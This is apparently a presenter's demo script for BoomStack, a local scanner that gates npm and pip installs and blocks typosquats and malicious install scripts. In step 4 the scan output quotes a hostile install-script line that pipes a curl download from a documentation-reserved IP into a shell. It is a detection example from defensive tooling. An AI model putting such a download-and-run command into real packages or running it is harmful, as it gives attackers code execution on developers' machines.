# Live demo

A seven-minute demo of BoomStack. It shows a real package passing, a typosquat and a malicious
install script being stopped, an install through the gate, and the evidence each run leaves behind.

Every command and output below comes from a real run on Windows 11 with Python 3.12 and npm 11.
Times, event ids and dates will differ on your machine. The test packages are handmade and
harmless: their "malicious" scripts only print text, and BoomStack never runs them.

## What you need

- Git, Python 3.11 or later, and Node.js 20.19 or later (or 22.12 or later) with npm.
- Network access for the setup. During the demo, steps 2 and 5 need registry.npmjs.org and
  api.osv.dev; everything else works offline (see [If something goes wrong](#if-something-goes-wrong)).

## Set up (once, with network, on the demo machine)

PowerShell:

```powershell
git clone https://github.com/spongebob2005/BOOMSTACK.git
cd BOOMSTACK
python -m venv .venv
.venv\Scripts\Activate.ps1
python -m pip install -e ".[dev]"
```

bash (Linux, macOS; in Git Bash on Windows, use `python` instead of `python3` and activate with
`source .venv/Scripts/activate`):

```bash
git clone https://github.com/spongebob2005/BOOMSTACK.git
cd BOOMSTACK
python3 -m venv .venv
source .venv/bin/activate
python -m pip install -e ".[dev]"
```

The rest is the same in both shells. Run it from the repository folder, with the virtual
environment active:

```text
pytest -q
python -m tests.fixtures.build_fixtures --out demo/fixtures
boomstack scan express@5.2.1
```

- `pytest -q` should end with every test passing.
- The fixture builder writes the handmade test packages to `demo/fixtures/`. Git ignores `demo/`.
- The express scan checks the network path and stores OSV's answer in
  `~/.boomstack/osv-cache/`. If OSV cannot be reached during the demo, an answer cached in the
  last 7 days is used, so run this on the demo machine on the day of the demo.

Build the website once, for the report viewer in step 6:

```text
cd web
npm ci
npm run build
cd ..
```

Just before the demo, open a second terminal and start the website:

```text
cd web
npm run preview
```

It serves the built site at <http://localhost:4173>. Leave it running.

## The demo (about 7 minutes)

Run every command from the repository folder with the virtual environment active.

### 1. The problem (1 minute, no commands)

- `npm install` runs a package's install scripts with your own rights, before anyone has read its
  code.
- Malicious packages rely on that: an install script that downloads and runs a program, or a name
  one letter away from a popular package.
- BoomStack stands in front of npm, and of pip in the same way. It looks the exact version up in OSV,
  downloads it, reads it in memory without running it, and decides Allow, Warn or Block. Only then
  does npm install the bytes that were scanned, with install scripts turned off.

### 2. A real package passes (1 minute, needs network)

```text
boomstack scan express@5.2.1
```

The start of the output:

```text
BOOM STACK scan: express@5.2.1 (npm, registry, developer mode)
Integrity: sha512 verified against registry.npmjs.org
Advisory:  OSV: no advisories for express@5.2.1
Verdict:   ALLOW   rule default, policy default-0.2 (builtin)
Risk:      0.10 of 1, band low   (warn at 0.40, block at 0.75; placeholder thresholds)
           s_rule 0.00   s_plugin 0.10   s_ml disabled   (s = max(s_rule, s_plugin))
Pipeline:  interception ok > resolution ok > advisories ok > acquisition ok > integrity ok >
           features ok > plugins ok > rules ok > ml disabled > risk ok > policy ok >
           install skipped > audit ok
```

Point at:

- **Advisory**: OSV has no advisory for this exact version. A version OSV lists as malicious is
  blocked at this point, before anything is downloaded.
- **Integrity**: the downloaded bytes match the sha512 hash the registry published.
- **Pipeline**: every stage and how it ended. `install skipped` because `scan` never installs.
- **Findings** (further down): each has a file, a line and the code excerpt. Only the LOW network
  finding counts towards the score; the INFO ones are shown but not counted.
- The thresholds are labelled as placeholders on every run.

### 3. A typosquat is stopped (1 minute)

```text
boomstack scan demo/fixtures/expresz-1.0.0.tgz
```

```text
BOOM STACK scan: expresz@1.0.0 (npm, local file, developer mode)
Integrity: computed (sha512) from the local file, not checked against a registry
Advisory:  local file: not looked up, because its name is only its own claim
Verdict:   WARN -> BLOCK (not confirmed: scan does not install)   rule warn-high, policy default-0.2 (builtin)
Risk:      0.49 of 1, band high   (warn at 0.40, block at 0.75; placeholder thresholds)
...
Findings: 1 (1 counted in the score)
  HIGH     name.edit_distance  name
           The name is one edit away from the popular package 'express'.
           > expresz vs express (distance 1)
...
Exit code 3: warn not confirmed
```

Point at:

- The name is one edit away from `express`, one of 430 popular npm names it is compared with. A
  test checks that no name on that list is flagged against another one on it.
- A Warn needs someone to confirm it. `scan` never installs, so nothing is confirmed and it exits
  with code 3. In CI, where nobody can confirm, the policy turns a Warn into a Block.
- The Advisory line: a local file is not looked up in OSV, because its name is only what its own
  `package.json` claims.

### 4. An install script that downloads and runs code is blocked (1 minute)

```text
boomstack scan demo/fixtures/bs-fixture-install-remote-1.0.0.tgz
```

```text
Verdict:   BLOCK   rule block-critical, policy default-0.2 (builtin)
Risk:      1.00 of 1, band critical   (warn at 0.40, block at 0.75; placeholder thresholds)
...
  CRITICAL hooks.remote_exec  package/package.json:6  [runs at install]
           An install script downloads code and runs it straight away.
           > curl -s http://192.0.2.1/x.sh | sh
...
Top reasons:
  - rule install_hook_remote_exec: an install script downloads code and runs it
...
Exit code 4: blocked by policy
```

Point at:

- The rule for a download piped to a shell sets the score to 1.0, so the package is blocked
  whatever the other findings say.
- The finding names the file and line, and quotes the script.
- Nothing ran. `192.0.2.1` is an address reserved for documentation, and the base64 payload in the
  same package only prints a message.

### 5. Install through the gate (1.5 minutes, needs network)

`install npm` must run inside a project folder, so make an empty one first:

```text
mkdir demo/project
cd demo/project
npm init -y
boomstack install npm express@5.2.1 --execute
cd ../..
```

It takes about half a minute, because all 66 packages that npm would add are scanned. The scan of express
is printed first, then:

```text
Dependencies: 65 other packages in this install, 65 of them allowed

Install:   ran npm install for 66 packages, each held to the hash of the scan
           installed only the files that were scanned, with scripts disabled; all 66 packages are in place, and no other package has changed
...
Exit code 0: allowed
```

Point at:

- One package that is not allowed would have stopped the whole install, and the report would name it.
- npm ran only after the Allow, with install scripts turned off. It got a lockfile with the hash of every
  scanned file, so it could not install anything else.
- Afterwards BoomStack compared `node_modules` with what it had scanned. If anything was missing or came
  besides, the run would fail with exit code 5, and `package.json` would be as before.

### 6. The evidence (1 minute)

Every run appends one line to the audit log. PowerShell:

```powershell
Get-Content $HOME\.boomstack\events.log -Tail 1
```

bash:

```bash
tail -n 1 ~/.boomstack/events.log
```

The line records the package, its hashes, the signals that fired, the score, the decision and the
exit code. It never records code excerpts or environment variables.

Save a full report as JSON and open it in the report viewer:

```text
boomstack scan demo/fixtures/bs-fixture-install-remote-1.0.0.tgz --json-out demo/report.json
```

Open <http://localhost:4173/report.html>, choose **Open a report file** and pick
`demo/report.json`. The file is read in the browser and never uploaded, and every string in it is
shown as text.

Finally, open [benchmark.md](benchmark.md): what each handmade test package got, and how long a
scan took. It is labelled as a small fixture set, not an evaluation.

### 7. Guarding an AI call (2 minutes)

Show what would leave the machine if someone pasted this into an AI app. Nothing is sent, and every
value is invented:

```text
echo "Mail asha.rao@college.example, password: hunter2xyz" | boomstack ai check -
```

- The service is not approved, and the call holds an email address and a password.
- Under **What the service would receive**, both are placeholders. The gateway puts the real values back
  into the answer, so the user can go on working.

`boomstack ai serve` does the same for real calls: it prints the address to set as an app's base URL.

### 8. Honest limits (1 minute, no commands)

- The scanner misses a lot. In the [evaluation](evaluation.md) it warned about or blocked 68% of the
  malicious test packages and about 2% of the harmless ones.
- The weights and the thresholds (0.40 to warn, 0.75 to block) are placeholders that have not been
  calibrated on labelled data. Every report says so.
- `scan` looks at the named package only. `install` scans everything that it would add, but each package on
  its own: an attack that is spread over several of them can be missed.
- The OSV check only catches versions that have already been reported. A new attack has to be
  caught by the code checks.
- The AI gateway protects only apps that are pointed at it. Its patterns miss data without a fixed
  shape, such as names.
- There is no machine-learning model yet.

## Run it again

Before each rehearsal, delete the project folder so step 5 starts from an empty project.
PowerShell:

```powershell
Remove-Item -Recurse -Force demo/project
```

bash:

```bash
rm -rf demo/project
```

## If something goes wrong

| Problem | What to do |
| --- | --- |
| No network at all | Steps 3, 4 and 6 work offline. For steps 2 and 5, open the report viewer and pick "express 5.2.1, scanned" and "express 5.2.1, installed": both are real runs. |
| The registry works but OSV does not | Step 2 still runs on the cached OSV answer. The Advisory line says when the answer was recorded and why it was used. |
| OSV fails and there is no cached answer | The scan ends incomplete: band unknown, Warn, exit code 3. This is deliberate: a package that could not be checked is never reported as clean. |
| `Activate.ps1` cannot be loaded | PowerShell's execution policy blocks it. Run `Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass` in that window, then activate again. |
| `boomstack` is not recognised | The virtual environment is not active in this terminal. Activate it again. |
| `install npm` exits with code 2 | It is not inside a folder with a `package.json`. Run it in `demo/project` after `npm init -y`. |
| Port 4173 is already in use | Stop the other program that uses it, then run `npm run preview` again. |

## Questions you may be asked

**How accurate is it?** On packages that played no part in tuning, it warned about or blocked 68% of the
malicious ones (95% margin: 62% to 73%) and 2% of the harmless ones. It blocked 42% of the malicious ones
outright. The lookup of known malicious versions was off, because it would have recognised the
samples. [evaluation.md](evaluation.md) has the details and says what was missed and why.

**Did you use real malware?** For the evaluation, yes: 1,121 samples from a public research dataset. They
were only read, in memory, in a sandbox without network access, and never installed or run. The packages
in this demo and in the tests are handmade and harmless.

**What if OSV has not heard of a malicious package yet?** Then the lookup finds nothing and the
code checks decide: install scripts, what the code does, the name, and the registry history.

**Why not just run `npm audit`?** `npm audit` checks a dependency tree against known vulnerability
advisories. It does not read the package's code, and when it runs as part of `npm install`, the
install scripts have already run.

**How does it compare with commercial scanners?** BoomStack runs locally with no account, installs
only the bytes it scanned and checks the lockfile afterwards, and shows the file, line and code
behind every finding. We have not compared detection with any other tool, so we make no claim
about which detects more.

## Before the review

- Setup done on the demo machine, and `pytest -q` passes there.
- `boomstack scan express@5.2.1` run on the day, so the OSV cache is fresh.
- The website built, and `npm run preview` starts.
- `demo/project` deleted, so step 5 starts from an empty project.
- The whole demo rehearsed twice and timed.
- A two-minute recording of steps 2 to 5, in case the network fails.
